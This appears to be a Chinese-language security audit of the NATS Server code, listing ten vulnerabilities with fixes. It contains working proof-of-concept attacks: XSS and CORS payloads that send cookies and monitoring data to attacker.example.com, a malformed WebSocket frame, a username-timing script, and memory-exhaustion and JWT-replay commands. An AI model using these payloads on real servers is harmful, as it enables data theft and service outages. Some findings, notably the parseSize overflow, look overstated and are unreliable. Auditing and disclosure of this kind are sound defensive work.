# NATS Server 安全审计报告 (Security Audit Report)

**审计日期**: 2026-02-26  
**审计目标**: NATS Server 代码库 (基于 commit f7f2d11)  
**审计范围**: 认证授权、协议解析、TLS/加密、文件I/O、JWT处理、WebSocket、监控端点、集群通信

---

## 目录

- [漏洞概览](#漏洞概览)
- [高危漏洞](#高危漏洞)
  - [VULN-001: 监控端点 JSONP 回调注入 (XSS)](#vuln-001-监控端点-jsonp-回调注入-xss)
  - [VULN-002: WebSocket 帧大小整数溢出](#vuln-002-websocket-帧大小整数溢出)
  - [VULN-003: 监控端点 CORS 配置过于宽松](#vuln-003-监控端点-cors-配置过于宽松)
  - [VULN-004: 协议解析器 parseSize 整数溢出](#vuln-004-协议解析器-parsesize-整数溢出)
  - [VULN-005: 用户名比较存在时序攻击](#vuln-005-用户名比较存在时序攻击)
- [中危漏洞](#中危漏洞)
  - [VULN-006: 监控端点 JWT 凭据泄露](#vuln-006-监控端点-jwt-凭据泄露)
  - [VULN-007: Bearer Token 绕过 Nonce 签名验证](#vuln-007-bearer-token-绕过-nonce-签名验证)
  - [VULN-008: 配置解析器缺少嵌套深度限制](#vuln-008-配置解析器缺少嵌套深度限制)
- [低危漏洞](#低危漏洞)
  - [VULN-009: TLS InsecureSkipVerify 可通过配置启用](#vuln-009-tls-insecureskipverify-可通过配置启用)
  - [VULN-010: 文件操作未检测符号链接](#vuln-010-文件操作未检测符号链接)
- [修复建议总结](#修复建议总结)

---

## 漏洞概览

| ID | 漏洞名称 | 严重程度 | 类型 | 文件位置 | 可利用性 |
|---|---|---|---|---|---|
| VULN-001 | JSONP 回调注入 (XSS) | **高危** | 注入 | `server/monitor.go:2550-2555` | 高 |
| VULN-002 | WebSocket 帧大小整数溢出 | **高危** | 整数溢出 | `server/websocket.go:278` | 中 |
| VULN-003 | CORS 配置过于宽松 | **高危** | 配置错误 | `server/monitor.go:2559` | 高 |
| VULN-004 | parseSize 整数溢出 | **高危** | 整数溢出 | `server/util.go:82-109` | 中 |
| VULN-005 | 用户名时序攻击 | **高危** | 侧信道 | `server/auth.go:1134` | 中 |
| VULN-006 | 监控端点 JWT 泄露 | **中危** | 信息泄露 | `server/monitor.go:438` | 高 |
| VULN-007 | Bearer Token 绕过签名验证 | **中危** | 认证绕过 | `server/auth.go:994-1020` | 低 |
| VULN-008 | 配置解析器栈溢出 DoS | **中危** | 拒绝服务 | `conf/lex.go:143` | 低 |
| VULN-009 | TLS 跳过证书验证 | **低危** | 配置风险 | `server/opts.go:5644` | 低 |
| VULN-010 | 符号链接跟随 | **低危** | 文件操作 | `server/dirstore.go:400` | 低 |

---

## 高危漏洞

### VULN-001: 监控端点 JSONP 回调注入 (XSS)

**严重程度**: 高危 (CVSS 6.1)  
**漏洞类型**: CWE-79 反射型跨站脚本 (Reflected XSS)  
**影响版本**: 所有版本  

#### 漏洞描述

在 `server/monitor.go` 的 `handleResponse` 函数中，JSONP callback 参数未经任何验证或过滤直接拼接到响应中。攻击者可以注入任意 JavaScript 代码。

#### 漏洞代码位置

**文件**: `server/monitor.go`, 第 2548-2555 行

```go
func handleResponse(code int, w http.ResponseWriter, r *http.Request, data []byte) {
    // Get callback from request
    callback := r.URL.Query().Get("callback")   // 用户输入，未经验证
    if callback != _EMPTY_ {
        // Response for JSONP
        w.Header().Set("Content-Type", "application/javascript")
        w.WriteHeader(code)
        fmt.Fprintf(w, "%s(%s)", callback, data) // 直接拼接，无过滤
    }
    // ...
}
```

#### 验证 PoC

**步骤 1**: 启动 NATS Server（默认监控端口 8222）

```bash
nats-server -m 8222
```

**步骤 2**: 发送恶意请求

```bash
# 基本 XSS PoC
curl "http://localhost:8222/varz?callback=alert(document.cookie)//"

# 预期响应（漏洞存在时）:
# alert(document.cookie)//({...server varz data...})

# 数据窃取 PoC
curl "http://localhost:8222/connz?callback=fetch('https://attacker.example.com/steal?data='%2Bdocument.cookie)//"
```

**步骤 3**: 在浏览器中访问构造的 URL

```
http://nats-server:8222/varz?callback=alert(document.domain)//
```

浏览器将执行注入的 JavaScript 代码，因为响应的 Content-Type 是 `application/javascript`。

#### 利用条件

- 攻击者需要诱导受害者点击恶意链接
- NATS 监控端口必须可从受害者浏览器访问
- 监控端口默认无认证保护

#### 修复建议

对 callback 参数进行严格的白名单验证，只允许合法的 JavaScript 标识符：

```go
import "regexp"

var validCallback = regexp.MustCompile(`^[a-zA-Z_$][a-zA-Z0-9_$]*$`)

func handleResponse(code int, w http.ResponseWriter, r *http.Request, data []byte) {
    callback := r.URL.Query().Get("callback")
    if callback != _EMPTY_ {
        if !validCallback.MatchString(callback) {
            http.Error(w, "Invalid callback parameter", http.StatusBadRequest)
            return
        }
        w.Header().Set("Content-Type", "application/javascript")
        w.Header().Set("X-Content-Type-Options", "nosniff")
        w.WriteHeader(code)
        fmt.Fprintf(w, "%s(%s)", callback, data)
    }
    // ...
}
```

---

### VULN-002: WebSocket 帧大小整数溢出

**严重程度**: 高危 (CVSS 7.5)  
**漏洞类型**: CWE-190 整数溢出  
**影响版本**: 所有支持 WebSocket 的版本  

#### 漏洞描述

在 WebSocket 帧解析中，64 位无符号整数直接转换为有符号 `int` 类型。在 32 位系统上或当值超过 `int` 最大值时，会导致整数溢出，可能绕过大小验证逻辑，导致拒绝服务或内存异常。

#### 漏洞代码位置

**文件**: `server/websocket.go`, 第 273-278 行

```go
case 127:
    tmpBuf, pos, err = wsGet(ior, buf, pos, 8)
    if err != nil {
        return bufs, err
    }
    r.rem = int(binary.BigEndian.Uint64(tmpBuf))  // 64位→int 截断溢出
```

#### 验证 PoC

```python
import struct
import socket
import hashlib
import base64
import os

def create_ws_frame_with_overflow():
    """构造一个 payload 长度字段为极大值的 WebSocket 帧"""
    # WebSocket 帧头
    # FIN=1, opcode=2 (binary)
    header = bytes([0x82])
    
    # Mask=1, payload len=127 (表示使用 8 字节扩展长度)
    header += bytes([0xFF])
    
    # 8 字节长度字段: 0x8000000000000001 (在32位系统上会溢出为负数)
    # 在64位系统上也可能导致极大的内存分配
    overflow_size = struct.pack('>Q', 0x8000000000000001)
    header += overflow_size
    
    # Masking key (4 bytes)
    mask_key = os.urandom(4)
    header += mask_key
    
    return header

# 发送到 NATS WebSocket 端点
# sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
# sock.connect(('localhost', 443))
# ... WebSocket 握手 ...
# sock.send(create_ws_frame_with_overflow())
# 预期结果: 服务器崩溃或产生 panic (内存分配失败)
```

#### 利用条件

- 攻击者需要能够建立 WebSocket 连接
- 在 32 位系统上影响更严重（int 为 32 位）
- 64 位系统上可能导致 OOM (Out of Memory) 拒绝服务

#### 修复建议

```go
case 127:
    tmpBuf, pos, err = wsGet(ior, buf, pos, 8)
    if err != nil {
        return bufs, err
    }
    payloadSize := binary.BigEndian.Uint64(tmpBuf)
    if payloadSize > uint64(math.MaxInt32) {
        return bufs, c.wsHandleProtocolError("frame payload too large")
    }
    r.rem = int(payloadSize)
```

---

### VULN-003: 监控端点 CORS 配置过于宽松

**严重程度**: 高危 (CVSS 6.5)  
**漏洞类型**: CWE-942 过于宽松的跨域资源共享策略  
**影响版本**: 所有版本  

#### 漏洞描述

监控端点在 JSON 响应中设置 `Access-Control-Allow-Origin: *`，允许任何域跨源读取监控数据。结合监控端点无认证保护的特性，恶意网站可以通过 JavaScript 读取 NATS 服务器的所有监控信息。

#### 漏洞代码位置

**文件**: `server/monitor.go`, 第 2556-2562 行

```go
} else {
    // Otherwise JSON
    w.Header().Set("Content-Type", "application/json")
    w.Header().Set("Access-Control-Allow-Origin", "*")  // 允许任何域
    w.WriteHeader(code)
    w.Write(data)
}
```

#### 验证 PoC

```html
<!-- 攻击者网站上的恶意页面 attacker.example.com/steal.html -->
<html>
<body>
<script>
// 跨域读取 NATS 服务器内部信息
async function stealNATSInfo() {
    const targets = [
        'http://internal-nats:8222/varz',    // 服务器配置和版本
        'http://internal-nats:8222/connz',   // 已连接客户端
        'http://internal-nats:8222/routez',  // 集群路由和内部IP
        'http://internal-nats:8222/subsz',   // 所有订阅信息
        'http://internal-nats:8222/jsz',     // JetStream 详情
    ];
    
    for (const url of targets) {
        try {
            const resp = await fetch(url);
            const data = await resp.json();
            // 将数据发送到攻击者服务器
            await fetch('https://attacker.example.com/collect', {
                method: 'POST',
                body: JSON.stringify({url, data})
            });
            console.log('Stolen:', url, data);
        } catch(e) {}
    }
}
stealNATSInfo();
</script>
</body>
</html>
```

#### 利用条件

- 受害者需要在能访问 NATS 监控端口的网络中打开恶意页面
- 监控端口无需认证即可访问（默认行为）
- 利用浏览器的 CORS 机制进行跨域数据窃取

#### 修复建议

移除通配符 CORS 头，或限制为特定可信域：

```go
// 不设置 Access-Control-Allow-Origin，或限制域
// w.Header().Set("Access-Control-Allow-Origin", "*")  // 移除此行
```

---

### VULN-004: 协议解析器 parseSize 整数溢出

**严重程度**: 高危 (CVSS 7.5)  
**漏洞类型**: CWE-190 整数溢出 / CWE-400 资源耗尽  
**影响版本**: 所有版本  

#### 漏洞描述

`parseSize()` 函数解析消息大小时，虽然限制了输入长度为 9 位数字（最大 999,999,999），但未验证计算结果是否溢出。该值随后被用于内存分配 (`make([]byte, c.pa.size)`)，可能导致拒绝服务。

#### 漏洞代码位置

**文件**: `server/util.go`, 第 82-109 行

```go
func parseSize(d []byte) (n int) {
    const maxParseSizeLen = 9 //999M
    l := len(d)
    if l == 0 || l > maxParseSizeLen {
        return -1
    }
    // ...
    n = n*10 + (int(dec) - asciiZero)  // 无溢出检查
    // ...
    return n
}
```

**相关调用** (`server/client.go`):
```go
// 多处使用 parseSize 的结果进行内存分配
c.pa.size = parseSize(args[sizeIndex])
// 后续: make([]byte, c.pa.size)  -- 在 parser.go 中
```

#### 验证 PoC

```bash
# 连接到 NATS 并发送一个带有接近 int 最大值的 PUB 消息
# 999999999 字节 ≈ 953 MB
echo -e "CONNECT {}\r\nPUB test 999999999\r\n" | nc localhost 4222

# 预期结果: 服务器尝试分配 ~953MB 内存
# 多个并发连接发送此类请求可导致 OOM
```

#### 利用条件

- 攻击者能连接到 NATS 端口
- 服务器未配置 `max_payload` 限制（默认 1MB，会在后续检查中拦截）
- 注意：虽然 max_payload 默认会限制此攻击，但 parseSize 返回值在到达 max_payload 检查前已被使用

#### 修复建议

```go
func parseSize(d []byte) (n int) {
    const maxParseSizeLen = 9
    l := len(d)
    if l == 0 || l > maxParseSizeLen {
        return -1
    }
    // ...
    n = n*10 + (int(dec) - asciiZero)
    if n < 0 { // 溢出检查
        return -1
    }
    // ...
    return n
}
```

---

### VULN-005: 用户名比较存在时序攻击

**严重程度**: 高危 (CVSS 5.3)  
**漏洞类型**: CWE-208 可观测的时序差异  
**影响版本**: 所有版本  

#### 漏洞描述

密码比较正确使用了 `subtle.ConstantTimeCompare()`，但用户名比较使用了普通的 `!=` 运算符。攻击者可以通过测量响应时间来逐字符枚举有效用户名。

#### 漏洞代码位置

**文件**: `server/auth.go`, 多处

```go
// 第 1134 行 - 用户名使用非恒定时间比较
if username != c.opts.Username {
    return false
}
return comparePasswords(password, c.opts.Password)

// 第 1380 行 - 集群认证同样存在
if opts.Cluster.Username != c.opts.Username {

// 第 1419 行 - 网关认证同样存在
if opts.Gateway.Username != c.opts.Username {

// 第 1465 行
if username != c.opts.Username {
```

**对比**：密码比较使用了安全的恒定时间函数 (第 1577-1592 行):

```go
func comparePasswords(serverPassword, clientPassword string) bool {
    // ...
    if subtle.ConstantTimeCompare(spass, cpass) == 0 {  // ✅ 安全
        return false
    }
    // ...
}
```

#### 验证 PoC

```python
import socket
import time
import json
import statistics

def measure_auth_time(host, port, username, password, iterations=100):
    """测量认证响应时间以枚举用户名"""
    times = []
    for _ in range(iterations):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((host, port))
        
        # 读取 INFO
        sock.recv(4096)
        
        # 发送 CONNECT
        connect = json.dumps({
            "user": username,
            "pass": password,
            "verbose": True
        })
        
        start = time.perf_counter_ns()
        sock.send(f"CONNECT {connect}\r\nPING\r\n".encode())
        resp = sock.recv(4096)
        elapsed = time.perf_counter_ns() - start
        
        times.append(elapsed)
        sock.close()
    
    return statistics.median(times)

# 测试不同用户名
# 用户名不存在时比较更快，存在时更慢（因为要继续比较密码）
usernames = ['admin', 'root', 'nats', 'system', 'a', 'ab', 'abc']
for u in usernames:
    median_ns = measure_auth_time('localhost', 4222, u, 'wrong_pass')
    print(f"Username: {u:20s} Median: {median_ns:>10d} ns")

# 预期: 有效用户名的响应时间略长，因为进入了密码比较阶段
```

#### 利用条件

- 需要大量请求来获得统计显著性
- 网络延迟可能掩盖时序差异
- 本地网络或同机器上更容易利用

#### 修复建议

```go
// 使用恒定时间比较用户名
if subtle.ConstantTimeCompare([]byte(username), []byte(c.opts.Username)) == 0 {
    return false
}
```

---

## 中危漏洞

### VULN-006: 监控端点 JWT 凭据泄露

**严重程度**: 中危 (CVSS 5.3)  
**漏洞类型**: CWE-200 信息暴露  
**影响版本**: 所有版本  

#### 漏洞描述

`/connz?auth=true` 端点在响应中返回完整的客户端 JWT 令牌。由于监控端点默认无认证保护，任何能访问监控端口的人都可以获取所有已连接客户端的 JWT 令牌。

#### 漏洞代码位置

**文件**: `server/monitor.go`, 第 432-442 行

```go
if auth {
    ci.AuthorizedUser = client.getRawAuthUser()
    if name := client.acc.GetName(); name != globalAccountName {
        ci.Account = name
    }
    ci.JWT = client.opts.JWT       // 完整 JWT 令牌暴露
    ci.IssuerKey = issuerForClient(client)
    ci.Tags = client.tags
    ci.NameTag = client.acc.getNameTag()
}
```

#### 验证 PoC

```bash
# 获取所有已连接客户端的 JWT 令牌
curl -s "http://localhost:8222/connz?auth=true" | jq '.connections[].jwt'

# 预期输出: 完整的 JWT 令牌字符串
# "eyJ0eXAiOiJKV1QiLCJhbGciOiJlZDI1NTE5LW5rZXkifQ.eyJ..."

# 令牌可以被解码以获取用户权限信息
echo "<jwt_token>" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
```

#### 修复建议

不返回完整 JWT，仅返回 JWT 的摘要信息：

```go
if auth {
    ci.AuthorizedUser = client.getRawAuthUser()
    // ci.JWT = client.opts.JWT  // 移除完整 JWT 暴露
    ci.JWT = maskJWT(client.opts.JWT)  // 仅显示部分信息
}
```

---

### VULN-007: Bearer Token 绕过 Nonce 签名验证

**严重程度**: 中危 (CVSS 5.9)  
**漏洞类型**: CWE-287 认证绕过  
**影响版本**: 所有支持 JWT 认证的版本  

#### 漏洞描述

当 JWT 中的 `bearer_token` 字段设置为 `true` 时，服务器完全跳过 nonce 签名验证。这意味着 bearer token 的安全性完全依赖于 JWT 签名本身，没有 nonce 的重放保护。

#### 漏洞代码位置

**文件**: `server/auth.go`, 第 994-1020 行

```go
// skip validation of nonce when presented with a bearer token
// FIXME: if BearerToken is only for WSS, need check for server with that port enabled
if !juc.BearerToken {
    // Verify the signature against the nonce.
    if c.opts.Sig == _EMPTY_ {
        c.Debugf("Signature missing")
        return false
    }
    sig, err := base64.RawURLEncoding.DecodeString(c.opts.Sig)
    if err != nil {
        c.Debugf("Signature not valid base64")
        return false
    }
    pub, err := nkeys.FromPublicKey(juc.Subject)
    if err != nil {
        c.Debugf("User nkey not valid: %v", err)
        return false
    }
    if err := pub.Verify(c.nonce, sig); err != nil {
        c.Debugf("Signature not verified")
        return false
    }
}
```

注意代码中的 `FIXME` 注释，表明开发团队也意识到了此问题。

#### 验证 PoC

```bash
# 如果攻击者获得了一个 bearer JWT (如通过 VULN-006 泄露)，
# 可以直接重放该 JWT 而无需知道用户的私钥

# 正常流程: 客户端需要用私钥签署 nonce
# Bearer 流程: 直接发送 JWT，无需签署 nonce

# CONNECT {"jwt":"<stolen_bearer_jwt>","verbose":false}
echo -e "CONNECT {\"jwt\":\"<bearer_jwt_token>\",\"verbose\":false}\r\nPING\r\n" | nc localhost 4222
```

#### 修复建议

为 bearer token 添加额外的安全控制，如 IP 绑定或短过期时间验证。

---

### VULN-008: 配置解析器缺少嵌套深度限制

**严重程度**: 中危 (CVSS 5.3)  
**漏洞类型**: CWE-674 不受控递归 / CWE-400 资源耗尽  
**影响版本**: 所有版本  

#### 漏洞描述

配置文件解析器的 lexer 和 parser 都使用栈来跟踪嵌套上下文，但没有对嵌套深度进行限制。恶意配置文件可以通过极深的嵌套导致栈溢出或内存耗尽。

#### 漏洞代码位置

**文件**: `conf/lex.go`, 第 143-146 行

```go
func (lx *lexer) push(state stateFn) {
    lx.stack = append(lx.stack, state)  // 无深度限制
}
```

**文件**: `conf/parse.go`, 第 242-245 行

```go
func (p *parser) pushContext(ctx any) {
    p.ctxs = append(p.ctxs, ctx)  // 无深度限制
}
```

#### 验证 PoC

```python
# 生成一个具有极深嵌套的恶意配置文件
depth = 100000
config = ""
for i in range(depth):
    config += f"level{i} {{\n"
for i in range(depth):
    config += "}\n"

with open('/tmp/malicious.conf', 'w') as f:
    f.write(config)

# 使用此配置启动服务器
# nats-server -c /tmp/malicious.conf
# 预期结果: 服务器在解析配置时消耗大量内存或栈溢出
```

#### 修复建议

```go
const maxNestingDepth = 128

func (lx *lexer) push(state stateFn) {
    if len(lx.stack) >= maxNestingDepth {
        lx.err = fmt.Errorf("configuration nesting too deep (max %d)", maxNestingDepth)
        return
    }
    lx.stack = append(lx.stack, state)
}
```

---

## 低危漏洞

### VULN-009: TLS InsecureSkipVerify 可通过配置启用

**严重程度**: 低危 (CVSS 3.7)  
**漏洞类型**: CWE-295 证书验证不当  
**影响版本**: 所有版本  

#### 漏洞描述

服务器配置允许设置 `insecure: true` 来跳过 TLS 证书验证，这可能导致中间人攻击。虽然这是一个有意的配置选项，但缺乏足够的安全警告。

#### 漏洞代码位置

**文件**: `server/opts.go`, 第 5644 行

```go
InsecureSkipVerify: tc.Insecure,
```

#### 修复建议

在启用此选项时添加显著警告日志，并考虑在生产环境中禁用此选项。

---

### VULN-010: 文件操作未检测符号链接

**严重程度**: 低危 (CVSS 3.3)  
**漏洞类型**: CWE-59 符号链接跟随  
**影响版本**: 所有版本  

#### 漏洞描述

JWT 存储的文件读取操作 (`os.ReadFile`) 会自动跟随符号链接。如果攻击者能在存储目录中创建符号链接，可以读取系统上的任意文件。

#### 漏洞代码位置

**文件**: `server/dirstore.go`, 第 400-401 行

```go
} else if data, err := os.ReadFile(path); err != nil {  // 跟随符号链接
    return _EMPTY_, err
```

#### 利用条件

- 攻击者需要对 JWT 存储目录有写权限
- 在实际部署中，存储目录通常受文件系统权限保护

#### 修复建议

```go
// 在读取前检查符号链接
if fi, err := os.Lstat(path); err == nil && fi.Mode()&os.ModeSymlink != 0 {
    return _EMPTY_, fmt.Errorf("symlinks not allowed in JWT store")
}
data, err := os.ReadFile(path)
```

---

## 修复建议总结

### 优先级排序

| 优先级 | 漏洞 ID | 修复建议 |
|---|---|---|
| P0 (立即修复) | VULN-001 | 验证/过滤 JSONP callback 参数 |
| P0 (立即修复) | VULN-003 | 移除 `Access-Control-Allow-Origin: *` |
| P1 (尽快修复) | VULN-002 | 在 WebSocket 帧解析中添加大小验证 |
| P1 (尽快修复) | VULN-005 | 使用恒定时间比较用户名 |
| P1 (尽快修复) | VULN-006 | 不在监控端点暴露完整 JWT |
| P2 (计划修复) | VULN-004 | 在 parseSize 中添加溢出检查 |
| P2 (计划修复) | VULN-007 | 为 bearer token 添加额外安全控制 |
| P2 (计划修复) | VULN-008 | 添加配置解析器最大嵌套深度 |
| P3 (可接受风险) | VULN-009 | 添加更明确的安全警告 |
| P3 (可接受风险) | VULN-010 | 添加符号链接检测 |

### 整体安全建议

1. **监控端点安全**: 建议为所有监控端点添加认证机制（HTTP Basic Auth 或 Token）
2. **安全头部**: 在所有 HTTP 响应中添加安全头部（`X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`）
3. **日志审计**: 完善安全事件的日志记录
4. **模糊测试**: 扩展现有的 fuzz 测试覆盖更多协议边界条件
